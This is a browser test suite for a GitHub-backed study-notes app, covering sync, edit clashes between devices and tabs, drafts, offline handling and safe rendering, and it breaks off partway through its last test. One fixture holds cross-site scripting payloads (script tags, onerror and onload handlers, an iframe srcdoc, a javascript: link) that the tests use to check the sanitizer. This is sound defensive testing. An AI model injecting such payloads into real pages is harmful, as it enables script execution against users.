// Opens the real app in Edge, as two devices sharing one pretend GitHub.   npm test
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { after, before, describe, test } from 'node:test';
import { chromium } from 'playwright-core';
import { pretendGitHub } from './pretend-github.mjs';

const note = (title, topic, body, more = '') => Buffer.from(`---\ntitle: ${title}\nsubject: Machine learning\ntopic: ${topic}\n${more}---\n\n${body}\n`);
const GIF = Buffer.from('R0lGODlhAQABAIAAAP8AAAAAACH5BAAAAAAALAAAAAABAAEAAAICRAEAOw==', 'base64');
const EVIL = `Before
<script>window.hacked = 'script'</script><img src="x" onerror="window.hacked='onerror'"><svg onload="window.hacked='svg'"></svg>
<iframe srcdoc="<script>parent.hacked='frame'</script>"></iframe><a id="evil" href="javascript:window.hacked='link'">click me</a>
<form action="https://example.com"><button>Send</button></form>

After`;

let browser;
before(async () => { browser = await chromium.launch({ channel: 'msedge' }); });
after(() => browser.close());

async function start(t) {
  const github = await pretendGitHub({
    keys: { good: { write: true }, second: { write: true }, reader: {} },
    libraries: {
      'me/notes': { private: true, files: {
        'notes/overfitting.md': note('Overfitting', 'Basics', 'Learns the noise.\n\n![dot](../files/dot.gif)', 'mark: rusty\n'),
        'notes/recall.md': note('Recall', 'Measuring results', '$$\\frac{TP}{TP + FN}$$\n\nInline $F_1$ here, but it costs $5 and $10.'),
        'notes/evil.md': note('Evil', 'Basics', EVIL),
        'files/dot.gif': GIF } },
      'friend/library': { private: false, files: { 'notes/theirs.md': note('Their note', 'Basics', 'Hello') } },
    },
  });
  const contexts = [];
  t.after(async () => { await Promise.all(contexts.map(c => c.close())); github.close(); });
  const device = async (options = {}) => {
    const context = await browser.newContext(options);
    contexts.push(context);
    context.setDefaultTimeout(8000);
    return Object.assign(await context.newPage(), { device: context });
  };
  const text = (slug, repo = 'me/notes') => github.libraries[repo].files[`notes/${slug}.md`]?.toString();
  return { github, device, text };
}

const PHONE = { viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true };
async function signIn(page, url, repo = 'me/notes', key = 'good') {
  if (url) await page.goto(url);
  await page.fill('#repo', repo);
  await page.fill('#key', key);
  await page.click('#signin button');
}
const open = async (page, title) => { await page.locator('#list a', { hasText: title }).click(); await page.locator('main h1', { hasText: title }).waitFor(); };
const edit = async (page, title, body) => { await open(page, title); await page.click('main a.button'); await page.fill('#edit-body', body); };
const save = page => page.click('#editor button:text-is("Save")');
const says = (page, words) => page.locator('#editor [role=status]', { hasText: words }).waitFor();
async function holdSaves(page) { // saves from this tab wait until the returned function is called
  let confirm; const held = new Promise(done => { confirm = done; });
  await page.route('**/repos/**', async route => { if (route.request().method() === 'PUT') await held; await route.continue(); });
  return confirm;
}
async function holdLoad(page, late = route => route.continue()) { // the next load waits until the returned function is called
  let answer; const held = new Promise(done => { answer = done; });
  await page.route('**/graphql', async route => { await held; await late(route); }, { times: 1 });
  return answer;
}
const comeBack = page => page.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));

describe('app', { concurrency: 8 }, () => {
  test('without the right key no notes show, and signing out clears them', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url, 'me/notes', 'wrong');
    await page.locator('#signin-message', { hasText: 'does not accept this key' }).waitFor();
    assert.equal(await page.locator('#list a').count(), 0);
    await signIn(page, '', 'me/missing');
    await page.locator('#signin-message', { hasText: "can't open me/missing" }).waitFor();
    await signIn(page, '', 'https://github.com/Me/Notes');
    await open(page, 'Overfitting');
    await page.click('#signout');
    assert.ok(!(await page.content()).includes('Learns the noise'));
    assert.equal(await page.evaluate(() => localStorage.getItem('library')), null);
    await page.reload();
    assert.ok(await page.isVisible('#signin'));
  });

  test('an edit on one device shows on the other, both ways, and keeps the mark', async t => {
    const { github, device, text } = await start(t);
    const [pc, phone] = [await device(), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    await open(phone, 'Overfitting');
    await edit(pc, 'Overfitting', 'Written on the PC: é ل 漢 🎉');
    await save(pc);
    await pc.locator('article', { hasText: 'Written on the PC: é ل 漢 🎉' }).waitFor();
    assert.match(text('overfitting'), /mark: rusty\n---\n\nWritten on the PC: é ل 漢 🎉\n$/);
    await comeBack(phone);
    await phone.locator('article', { hasText: 'Written on the PC' }).waitFor();
    await phone.click('main a.button'); await phone.fill('#edit-body', 'Written on the phone'); await save(phone);
    await phone.locator('article', { hasText: 'Written on the phone' }).waitFor();
    await comeBack(pc);
    await pc.locator('article', { hasText: 'Written on the phone' }).waitFor();
  });

  test('editing the same note on both devices shows both and loses nothing', async t => {
    const { github, device, text } = await start(t);
    const [pc, phone] = [await device(), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    await edit(pc, 'Overfitting', 'PC version'); await edit(phone, 'Overfitting', 'Phone version');
    await save(pc); await pc.locator('article', { hasText: 'PC version' }).waitFor();
    await save(phone);
    await phone.locator('.clash pre', { hasText: 'PC version' }).waitFor();
    assert.equal(await phone.inputValue('#edit-body'), 'Phone version');
    assert.match(text('overfitting'), /PC version/);
    await phone.reload(); // the clash is still unsolved after closing the page
    assert.equal(await phone.inputValue('#edit-body'), 'Phone version');
    await save(phone);
    await phone.click('.clash button:text-is("Save mine")');
    await phone.locator('article', { hasText: 'Phone version' }).waitFor();
    assert.match(text('overfitting'), /Phone version/);
  });

  test('keeping the other version, and a note deleted elsewhere', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    const answers = ['dismiss', 'accept']; page.on('dialog', d => d[answers.shift()]());
    await signIn(page, github.url);
    await edit(page, 'Overfitting', 'Mine');
    github.libraries['me/notes'].files['notes/overfitting.md'] = note('Overfitting', 'Basics', 'Theirs');
    await save(page);
    await page.click('text=Keep the other version'); // asks first, and "no" keeps the edit
    assert.deepEqual(answers, ['accept']); assert.equal(await page.inputValue('#edit-body'), 'Mine');
    await page.click('text=Keep the other version');
    await page.locator('article', { hasText: 'Theirs' }).waitFor();
    await page.click('main a.button'); await page.fill('#edit-body', 'Mine again');
    delete github.libraries['me/notes'].files['notes/overfitting.md'];
    await save(page);
    await page.locator('.clash', { hasText: 'was deleted on another device' }).waitFor();
    await page.click('.clash button:text-is("Save mine")');
    await page.locator('article', { hasText: 'Mine again' }).waitFor();
    assert.match(text('overfitting'), /Mine again/);
  });

  test('a draft survives closing the page, going offline and a cancelled key', async t => {
    const { github, device, text } = await start(t);
    let page = await device();
    const { device: context } = page;
    await signIn(page, github.url);
    await edit(page, 'Overfitting', 'Long edit');
    await page.close();
    page = await context.newPage(); await page.goto(github.url);
    await page.locator('#list a', { hasText: 'Unsaved' }).click();
    await page.click('text=Continue editing');
    assert.equal(await page.inputValue('#edit-body'), 'Long edit');
    await context.setOffline(true); await save(page);
    await says(page, "Can't reach GitHub");
    await page.fill('#edit-body', 'Longer edit');
    await context.setOffline(false);
    delete github.keys.good; await save(page);
    await says(page, 'does not accept this key');
    await page.click('text=Sign in again');
    await page.locator('#signin-message', { hasText: 'Unsaved edits kept on this device: 1' }).waitFor();
    assert.equal(await page.inputValue('#repo'), 'me/notes');
    await signIn(page, '', 'me/notes', 'second');
    await page.waitForSelector('#edit-body');
    assert.equal(await page.inputValue('#edit-body'), 'Longer edit');
    await save(page);
    await page.locator('article', { hasText: 'Longer edit' }).waitFor();
    assert.match(text('overfitting'), /Longer edit/);
    assert.equal(await page.locator('#list a', { hasText: 'Unsaved' }).count(), 0);
  });

  test('text typed after pressing Save on a slow connection is kept', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    const confirm = await holdSaves(page);
    await edit(page, 'Overfitting', 'First'); await save(page);
    await page.goBack(); await page.click('text=Continue editing');
    await page.locator('main', { hasText: 'still being saved' }).waitFor();
    confirm();
    await page.fill('#edit-body', 'First and second'); // the editor opened by itself
    await save(page);
    await page.locator('article', { hasText: 'First and second' }).waitFor();
    assert.match(text('overfitting'), /First and second/);
    assert.equal(await page.locator('#list a', { hasText: 'Unsaved' }).count(), 0);

    const confirmNew = await holdSaves(page);
    await page.click('text=New note'); await page.fill('#edit-title', 'One'); await save(page);
    await page.goBack(); await page.click('text=New note');
    confirmNew();
    await page.fill('#edit-title', 'Two'); await save(page);
    await page.locator('main h1', { hasText: 'Two' }).waitFor();
    assert.ok(text('one') && text('two'));
  });

  test('a slow save does not pull you away from another note', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    const confirm = await holdSaves(page);
    await edit(page, 'Overfitting', 'Slow one'); await save(page);
    await edit(page, 'Recall', 'Typing here');
    confirm();
    await page.waitForFunction(() => !localStorage.getItem('draft:me/notes:overfitting'));
    assert.match(text('overfitting'), /Slow one/);
    assert.equal(await page.inputValue('#edit-body'), 'Typing here');
  });

  test('a slow save shows on the page once it is done', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    const confirm = await holdSaves(page);
    await edit(page, 'Overfitting', 'New text'); await save(page); await page.goBack();
    await page.locator('main .warn', { hasText: 'unsaved edit' }).waitFor();
    confirm();
    await page.locator('article', { hasText: 'New text' }).waitFor();
    assert.equal(await page.locator('main .warn').count(), 0);
  });

  test('switching library while notes are loading does not mix them', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await page.locator('#list a').first().waitFor();
    let answer; const held = new Promise(done => { answer = done; });
    await page.route('**/graphql', async route => { await held; await route.continue(); }, { times: 1 });
    await comeBack(page);
    await page.click('#signout');
    await signIn(page, '', 'friend/library'); await page.locator('#list a', { hasText: 'Their note' }).waitFor();
    const late = page.waitForResponse('**/graphql'); answer(); await late;
    await page.waitForTimeout(200);
    assert.deepEqual(await page.locator('#list a span').allTextContents(), ['Their note']);
  });

  test('a save that is still busy never lands in the library opened after it', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    github.libraries['me/notes'].files['notes/secret.md'] = note('Secret', 'Basics', 'Made on the phone');
    const confirm = await holdSaves(page);
    await page.click('text=New note'); await page.fill('#edit-title', 'Secret'); await page.fill('#edit-body', 'Private text'); await save(page);
    await page.click('#signout');
    await signIn(page, '', 'friend/library'); await page.locator('#list a', { hasText: 'Their note' }).waitFor();
    confirm();
    for (let i = 0; i < 40 && !text('secret-2') && !text('secret', 'friend/library'); i++) await page.waitForTimeout(50);
    assert.deepEqual(Object.keys(github.libraries['friend/library'].files), ['notes/theirs.md']);
    assert.match(text('secret-2'), /Private text/);
    assert.equal(await page.locator('#list a').count(), 1);
  });

  test('with full storage the edit stays while the page is open, and the app asks before it goes', async t => {
    const { github, device } = await start(t);
    const page = await device();
    const asked = []; page.on('dialog', d => { asked.push(d.type()); return d.dismiss(); });
    await signIn(page, github.url); await open(page, 'Overfitting');
    await page.evaluate(() => { for (let s = 'x'.repeat(1 << 20); s.length;) try { localStorage.setItem('fill' + Math.random(), s); } catch { s = s.slice(0, s.length >> 1); } });
    await page.click('main a.button'); await page.fill('#edit-body', 'No room for this');
    await page.locator('#editor .warn').waitFor();
    await page.click('#editor button:text-is("Cancel")');
    assert.deepEqual(asked, ['confirm']);
    await open(page, 'Recall'); await open(page, 'Overfitting'); await page.click('text=Continue editing');
    assert.equal(await page.inputValue('#edit-body'), 'No room for this');
    await page.close({ runBeforeUnload: true });
    for (let i = 0; i < 40 && asked.length < 2; i++) await new Promise(done => setTimeout(done, 50));
    assert.deepEqual(asked, ['confirm', 'beforeunload']);
    await save(page); await page.locator('article', { hasText: 'No room for this' }).waitFor();
  });

  test('blocked storage gives an explanation, not an empty page', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await page.addInitScript(() => Object.defineProperty(window, 'localStorage', { get() { throw new DOMException('denied', 'SecurityError'); } }));
    await page.goto(github.url);
    await page.locator('body', { hasText: 'This browser blocks storage' }).waitFor();
  });

  test('files made outside the app are read correctly', async t => {
    const { github, device, text } = await start(t);
    const { files } = github.libraries['me/notes'];
    files['notes/bom.md'] = Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), note('Saved by Windows', 'Basics', 'Text', 'mark: rusty\n')]);
    files['notes/rule.md'] = Buffer.from('---\nBetween two lines\n---\nAfter\n');
    files['notes/huge.md'] = note('Huge', 'Basics', 'x '.repeat(300 * 1024));
    files['notes/folder/inside.md'] = note('Inside', 'Basics', 'x');
    files['notes/broken.md'] = Buffer.from([0, 1, 2]);
    const page = await device();
    await signIn(page, github.url);
    await edit(page, 'Saved by Windows', 'Changed'); await save(page);
    await page.locator('article', { hasText: 'Changed' }).waitFor();
    assert.match(text('bom'), /^---\ntitle: Saved by Windows\n[\s\S]*mark: rusty\n---\n\nChanged\n$/);
    await open(page, 'rule');
    assert.match(await page.locator('article').innerText(), /Between two lines[\s\S]*After/);
    await open(page, 'Huge');
    assert.ok(await page.isVisible('text=Too long to edit here'));
    await page.goto(github.url + '#edit/huge'); await page.locator('main', { hasText: 'Too long to edit here' }).waitFor();
    assert.equal(await page.locator('#editor').count(), 0);
  });

  test('a clash with a version too long to show keeps the edit', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    await edit(page, 'Overfitting', 'Mine');
    github.libraries['me/notes'].files['notes/overfitting.md'] = note('Overfitting', 'Basics', 'x '.repeat(600 * 1024));
    await save(page);
    await says(page, 'too long to show here');
    assert.equal(await page.inputValue('#edit-body'), 'Mine');
    assert.ok(text('overfitting').length > 1e6);
  });

  test('titles that make difficult file names still save', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    for (const title of ['Con', 'a'.repeat(59) + '𠮷 and more', '???']) {
      await page.click('text=New note'); await page.fill('#edit-title', title); await save(page);
      await page.locator('main h1', { hasText: title }).waitFor();
    }
    assert.ok(text('con-note') && text('a'.repeat(59) + '𠮷') && text('note'));
    assert.equal(text('con'), undefined);
  });

  test('a slow picture still shows', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await page.locator('#list a').first().waitFor();
    await page.evaluate(() => { const real = AbortSignal.timeout; AbortSignal.timeout = ms => real.call(AbortSignal, ms / 100); }); // 30 s becomes 0.3 s
    await page.route('**/files/**', async route => { await new Promise(done => setTimeout(done, 800)); await route.continue(); });
    await open(page, 'Overfitting');
    await page.waitForFunction(() => document.querySelector('article img')?.naturalWidth === 1);
  });

  test('nothing sticks out on a narrow phone', async t => {
    const { github, device } = await start(t);
    const { files } = github.libraries['me/notes'];
    files['notes/long.md'] = note('A long title that needs more than one line in the list', 'Basics', 'Text $\\text{precision} = \\frac{TP}{TP+FP} + \\text{something long here} + \\text{and more}$ end.\n\nMid $$F_1$$ sentence.\n\n`' + 'code'.repeat(40) + '`', 'mark: forgot\n');
    files['notes/word.md'] = note('W'.repeat(60), 'Basics', 'x', 'mark: rusty\n');
    const page = await device({ ...PHONE, viewport: { width: 320, height: 640 } });
    await signIn(page, github.url); await page.locator('#list a').first().waitFor();
    const outside = await page.evaluate(() => [...document.querySelectorAll('#list a')].filter(row => {
      const edges = node => { const range = document.createRange(); range.selectNodeContents(node); return range.getBoundingClientRect(); }; // the text itself, not its box
      const [name, mark] = [...row.children].map(edges);
      return mark.width && (mark.right > row.getBoundingClientRect().right - 9 || name.right > mark.left);
    }).map(row => row.textContent));
    assert.deepEqual(outside, []);
    await open(page, 'A long title');
    assert.ok(await page.evaluate(() => document.documentElement.scrollWidth) <= 320);
    assert.equal(await page.locator('article math').count(), 2);
    assert.ok(!(await page.locator('article').innerText()).includes('$$'));
  });

  test('two tabs cannot replace or delete each other\'s text', async t => {
    const { github, device, text } = await start(t);
    const one = await device();
    await signIn(one, github.url);
    const two = await one.device.newPage(); await two.goto(github.url);
    await edit(one, 'Overfitting', 'From tab one');
    await open(two, 'Overfitting'); await two.click('main a.button');
    await two.locator('main', { hasText: 'in another tab' }).waitFor();
    assert.equal(await two.locator('#edit-body').count(), 0);
    await one.bringToFront(); // Edge slows down a tab nobody is looking at
    await save(one); // the waiting tab opens by itself, with the version that was just saved
    await two.waitForSelector('#edit-body');
    assert.equal(await two.inputValue('#edit-body'), 'From tab one');
    await two.bringToFront(); await two.fill('#edit-body', 'Then tab two');

    await one.bringToFront(); await one.locator('article', { hasText: 'From tab one' }).waitFor();
    await one.click('main a.button'); await one.click('text=Edit here instead'); // take it back: the draft comes along
    await one.waitForSelector('#edit-body');
    assert.equal(await one.inputValue('#edit-body'), 'Then tab two');
    await says(two, 'typing here is switched off');
    assert.ok(await two.isDisabled('#edit-body'));
    await save(one); await one.locator('article', { hasText: 'Then tab two' }).waitFor();
    assert.match(text('overfitting'), /Then tab two/);

    await one.click('text=New note'); await one.fill('#edit-title', 'Tab one note');
    await two.bringToFront(); await two.click('text=New note'); await two.locator('main', { hasText: 'in another tab' }).waitFor();
    await one.close(); // closing a tab frees the draft
    await two.waitForSelector('#edit-title');
    assert.equal(await two.inputValue('#edit-title'), 'Tab one note');
  });

  test('taking over while the other tab is saving keeps the newer text', async t => {
    const { github, device, text } = await start(t);
    const one = await device();
    await signIn(one, github.url);
    const two = await one.device.newPage(); await two.goto(github.url);
    const confirm = await holdSaves(one);
    await edit(one, 'Overfitting', 'First'); await save(one);
    await open(two, 'Overfitting'); await two.click('main a.button'); await two.click('text=Edit here instead');
    await two.fill('#edit-body', 'First and more');
    confirm(); await one.locator('article', { hasText: 'First' }).waitFor();
    await two.reload();
    assert.equal(await two.inputValue('#edit-body'), 'First and more');
    await save(two); // GitHub has "First" by now: this device sent that itself, so it is no clash
    await two.locator('article', { hasText: 'First and more' }).waitFor();
    assert.match(text('overfitting'), /First and more/);
  });

  test('a tab that is still loading gives way when another tab takes over', async t => {
    const { github, device } = await start(t);
    const one = await device();
    await signIn(one, github.url); await one.locator('#list a').first().waitFor();
    const two = await one.device.newPage(); await two.goto(github.url);
    await one.bringToFront(); await edit(one, 'Overfitting', 'First');
    await two.bringToFront(); await open(two, 'Overfitting'); await two.click('main a.button'); await two.locator('main', { hasText: 'in another tab' }).waitFor();
    const answer = await holdLoad(two), loading = two.waitForRequest('**/graphql');
    await one.bringToFront(); await save(one); await loading; // tab two has its turn now, and fetches the saved version
    await one.locator('article', { hasText: 'First' }).waitFor();
    await one.click('main a.button'); await one.click('text=Edit here instead'); await one.fill('#edit-body', 'Second');
    const late = two.waitForResponse('**/graphql'); answer(); await late;
    await two.bringToFront(); await two.waitForTimeout(200);
    assert.equal(await two.locator('#edit-body').count(), 0);
    await one.bringToFront(); await save(one); await two.bringToFront(); // still waiting its turn
    await two.waitForSelector('#edit-body');
    assert.equal(await two.inputValue('#edit-body'), 'Second');
  });

  test('a tab that lost its note stays switched off when its save ends in a clash', async t => {
    const { github, device } = await start(t);
    const one = await device();
    await signIn(one, github.url); await one.locator('#list a').first().waitFor();
    const two = await one.device.newPage(); await two.goto(github.url);
    await one.bringToFront();
    const confirm = await holdSaves(one);
    await edit(one, 'Overfitting', 'Mine'); await save(one);
    await two.bringToFront(); await open(two, 'Overfitting'); await two.click('main a.button'); await two.click('text=Edit here instead'); await two.waitForSelector('#edit-body');
    github.libraries['me/notes'].files['notes/overfitting.md'] = note('Overfitting', 'Basics', 'From the phone');
    await one.bringToFront();
    const looked = one.waitForResponse(r => r.request().method() === 'GET' && r.url().endsWith('overfitting.md')); confirm(); await looked;
    await one.waitForTimeout(200);
    await says(one, 'typing here is switched off');
    assert.ok(await one.isDisabled('#edit-body')); assert.ok(await one.locator('.clash').isHidden());
  });

  test('text added after a lost answer goes into the same note', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    const lose = () => page.route('**/repos/**', async route => { await route.fetch(); await route.abort(); }, { times: 1 });
    await page.click('text=New note'); await page.fill('#edit-title', 'Lasso'); await page.fill('#edit-body', 'First');
    await lose(); await save(page); await says(page, "Can't reach GitHub");
    await page.fill('#edit-body', 'First, second');
    await page.route('**/repos/**', route => route.abort(), { times: 1 }); await save(page); await says(page, "Can't reach GitHub"); // this one never arrives
    await page.reload(); await page.fill('#edit-title', 'Lasso regression'); await page.fill('#edit-body', 'First, second, third'); await save(page);
    await page.locator('article', { hasText: 'First, second, third' }).waitFor();
    assert.deepEqual(Object.keys(github.libraries['me/notes'].files).filter(f => f.includes('lasso')), ['notes/lasso.md']);
    assert.match(text('lasso'), /title: Lasso regression[\s\S]*First, second, third/);

    await page.click('main a.button'); await page.fill('#edit-body', 'Fourth'); // the same with a note that exists already
    await lose(); await save(page); await says(page, "Can't reach GitHub");
    await page.fill('#edit-body', 'Fourth, fifth'); await save(page);
    await page.locator('article', { hasText: 'Fourth, fifth' }).waitFor();
  });

  test('signing out in one tab signs out the others', async t => {
    const { github, device } = await start(t);
    const one = await device();
    await signIn(one, github.url); await one.locator('#list a').first().waitFor();
    const two = await one.device.newPage(); await two.goto(github.url);
    await edit(two, 'Overfitting', 'Not saved yet');
    await one.bringToFront(); await one.click('#signout');
    await two.bringToFront(); await two.locator('#signin-message', { hasText: 'signed out in another tab. Unsaved edits kept on this device: 1' }).waitFor();
    assert.equal(await two.locator('#list a, main *').count(), 0);
    await comeBack(two); await two.waitForTimeout(200);
    assert.ok(await two.isHidden('#app'));
  });

  test('a note that got too long elsewhere: a draft still opens, the cut text does not', async t => {
    const { github, device } = await start(t);
    const { files } = github.libraries['me/notes'], long = note('Overfitting', 'Basics', 'x '.repeat(300 * 1024));
    const one = await device();
    await signIn(one, github.url); await one.locator('#list a').first().waitFor();
    const two = await one.device.newPage(); await two.goto(github.url);
    await one.bringToFront(); await edit(one, 'Overfitting', 'My draft');
    await two.bringToFront(); await open(two, 'Overfitting'); await two.click('main a.button'); await two.locator('main', { hasText: 'in another tab' }).waitFor();
    files['notes/overfitting.md'] = long;
    await one.bringToFront(); await one.goBack(); await one.reload();
    await two.bringToFront(); await two.waitForSelector('#edit-body'); // the draft came along
    assert.equal(await two.inputValue('#edit-body'), 'My draft');
    await two.goBack(); await one.bringToFront(); await one.locator('main', { hasText: 'You have an unsaved edit' }).waitFor();
    await one.click('text=Continue editing'); await one.waitForSelector('#edit-body');
    assert.equal(await one.inputValue('#edit-body'), 'My draft');
    await two.bringToFront(); await two.click('text=Continue editing'); await two.locator('main', { hasText: 'in another tab' }).waitFor();
    await one.bringToFront(); one.once('dialog', d => d.accept()); await one.click('#editor button:text-is("Cancel")');
    await two.bringToFront(); await two.locator('main', { hasText: 'Too long to edit here' }).waitFor(); // its turn, but only the cut text is left
    assert.equal(await two.locator('#editor').count(), 0);
  });

  test('when GitHub asks to slow down, the key is not blamed', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    await edit(page, 'Overfitting', 'Mine');
    await page.route('**/repos/**', route => route.fulfill({ status: 403, json: { message: 'You have exceeded a secondary rate limit. Please wait a few minutes before you try again.' } }), { times: 1 });
    await save(page); await says(page, 'slow down');
    await page.route('**/graphql', route => route.fulfill({ json: { errors: [{ type: 'RATE_LIMITED', message: 'API rate limit exceeded for user ID 1.' }] } }), { times: 1 });
    await comeBack(page); await page.locator('#list-message', { hasText: 'slow down' }).waitFor();
  });

  test('a list that was asked for before a save does not bring the old text back', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await page.locator('#list a').first().waitFor();
    let answer; const held = new Promise(done => { answer = done; });
    await page.route('**/graphql', async route => { const old = await route.fetch(); await held; await route.fulfill({ response: old }); }, { times: 1 });
    await comeBack(page);
    await edit(page, 'Overfitting', 'New text'); await save(page); await page.locator('article', { hasText: 'New text' }).waitFor();
    const late = page.waitForResponse('**/graphql'); answer(); await late; await page.waitForTimeout(200);
    assert.match(await page.locator('article').innerText(), /New text/);
  });

  test('late answers from a library you left are ignored', async t => {
    const { github, device } = await start(t);
    const page = await device();
    const friend = async () => assert.deepEqual([await page.locator('#list a span').allTextContents(), await page.textContent('#library'), await page.textContent('#list-message'), await page.evaluate(() => JSON.parse(localStorage.library).repo)],
      [['Their note'], 'friend/library', 'Anyone can read this library. Make the repository private on GitHub.', 'friend/library']);
    await page.goto(github.url);
    let answer = await holdLoad(page);
    await signIn(page, '', 'me/notes'); await signIn(page, '', 'friend/library'); await page.locator('#list a').first().waitFor(); // changed your mind while it was opening
    const late = page.waitForResponse('**/graphql'); answer(); await late; await page.waitForTimeout(200);
    await friend();
    await page.click('#signout'); await signIn(page, '', 'me/notes'); await page.locator('#list a', { hasText: 'Recall' }).waitFor();
    answer = await holdLoad(page, route => route.abort());
    await comeBack(page); await page.click('#signout'); await signIn(page, '', 'friend/library'); await page.locator('#list a').first().waitFor();
    const failed = page.waitForEvent('requestfailed'); answer(); await failed; await page.waitForTimeout(200);
    await friend();
  });

  test('unusual notes show, and their links cannot replace the app', async t => {
    const { github, device } = await start(t);
    const { files } = github.libraries['me/notes'];
    files['notes/drawing.md'] = note('Drawing', 'Basics', `<svg width="40" height="40"><a href="https://example.com/svg"><rect width="40" height="40"/></a></svg>
      <svg width="40" height="40"><a xlink:href="https://example.com/old"><rect width="40" height="40"/></a></svg> [link](https://example.com/link) ![out](https://example.com/out.png)
      <img src="../files/dot.gif" width="40" height="40" usemap="#user-content-map"><map name="map"><area shape="rect" coords="0,0,40,40" href="https://example.com/area"></map>`);
    files['notes/deep.md'] = note('Deep', 'Basics', '>'.repeat(6000) + ' bottom');
    const page = await device();
    await page.device.route('https://example.com/**', route => route.fulfill({ body: 'elsewhere' }));
    await signIn(page, github.url);
    await open(page, 'Recall'); await open(page, 'Drawing');
    await page.locator('article', { hasText: 'https://example.com/out.png not shown: it is on another website.' }).waitFor();
    for (const link of ['svg a[href]', 'svg a:not([href])', 'p > a', 'img[usemap]']) {
      const [popup] = await Promise.all([page.device.waitForEvent('page'), page.locator(`article ${link}`).first().click({ force: true })]);
      await popup.waitForLoadState();
      assert.equal(await popup.evaluate(() => window.opener), null); assert.ok(await page.isVisible('main h1:text-is("Drawing")'), link);
      await popup.close();
    }
    await open(page, 'Deep'); await page.locator('article', { hasText: 'bottom' }).waitFor();
  });

  test('a lost answer or a busy moment does not look like a clash or save twice', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    await page.click('text=New note');
    await page.fill('#edit-title', 'Cross-validation: k folds'); await page.fill('#edit-topic', 'Basics'); await page.fill('#edit-body', 'Split k times');
    await page.route('**/repos/**', async route => { await route.fetch(); await route.abort(); }, { times: 1 }); // saved, but the answer never arrives
    await save(page);
    await says(page, "Can't reach GitHub");
    assert.match(text('cross-validation-k-folds'), /Split k times/);
    await comeBack(page); await page.locator('#list a', { hasText: 'Cross-validation' }).nth(1).waitFor(); // the draft and the note that did arrive
    await save(page);
    await page.locator('main h1', { hasText: 'Cross-validation: k folds' }).waitFor();
    assert.match(text('cross-validation-k-folds'), /title: "Cross-validation: k folds"/);
    assert.equal(text('cross-validation-k-folds-2'), undefined);
    await page.click('main a.button'); await page.fill('#edit-body', 'Again');
    github.busyNextSave = true; await save(page);
    await page.locator('article', { hasText: 'Again' }).waitFor();
  });

  test('two new notes with the same title are both kept', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    github.libraries['me/notes'].files['notes/ridge.md'] = note('Ridge', 'Regression', 'From the phone');
    await page.click('text=New note'); await page.fill('#edit-title', 'Ridge'); await page.fill('#edit-body', 'From the PC'); await save(page);
    await page.locator('article', { hasText: 'From the PC' }).waitFor();
    assert.match(text('ridge'), /From the phone/); assert.match(text('ridge-2'), /From the PC/);
  });

  test('a read-only key cannot save, and the edit is kept', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url, 'me/notes', 'reader');
    await edit(page, 'Overfitting', 'Try'); await save(page);
    await says(page, 'not change them');
    assert.equal(await page.inputValue('#edit-body'), 'Try');
  });

  test('another repository opens that one, and warns when it is public', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url, 'friend/library');
    await page.locator('#list a', { hasText: 'Their note' }).waitFor();
    assert.equal(await page.locator('#list a').count(), 1);
    await page.locator('#list-message', { hasText: 'Anyone can read this library' }).waitFor();
  });

  test('search finds words in titles and text', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await page.locator('#list a').first().waitFor();
    await page.fill('#search', 'noise LEARNS');
    assert.deepEqual(await page.locator('#list a span').allTextContents(), ['Overfitting']);
    await page.fill('#search', 'zebra'); await page.locator('#list-message', { hasText: 'No note matches' }).waitFor();
  });

  test('pictures and formulas show', async t => {
    const { github, device } = await start(t);
    const page = await device(PHONE);
    await signIn(page, github.url);
    await open(page, 'Overfitting');
    await page.waitForFunction(() => document.querySelector('article img')?.naturalWidth === 1);
    const bytes = await page.evaluate(async () => { // the GIF is passed on unchanged
      const img = document.querySelector('article img'); return new Promise(done => { const c = document.createElement('canvas'); c.width = c.height = 1; const x = c.getContext('2d'); x.drawImage(img, 0, 0); done([...x.getImageData(0, 0, 1, 1).data]); });
    });
    assert.deepEqual(bytes, [255, 0, 0, 255]);
    await page.click('.back'); await open(page, 'Recall');
    assert.equal(await page.locator('article math').count(), 2);
    assert.ok((await page.locator('article mfrac').boundingBox()).height > 20);
    assert.match(await page.locator('article').innerText(), /costs \$5 and \$10/);
    assert.ok(!(await page.locator('article').innerText()).includes('\\frac'));
  });

  test('a script hidden in a note does not run, and nothing can be sent elsewhere', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await open(page, 'Evil');
    await page.locator('article', { hasText: 'After' }).waitFor();
    await page.locator('article a', { hasText: 'click me' }).click({ force: true }).catch(() => {});
    assert.equal(await page.locator('article script, article iframe, article form, article [onerror], article [onload]').count(), 0);
    // second wall: put the same code in the page behind the sanitizer's back
    const result = await page.evaluate(async evil => {
      const box = document.createElement('div'); box.innerHTML = evil; document.body.append(box);
      const script = document.createElement('script'); script.textContent = "window.hacked = 'inline'"; document.body.append(script);
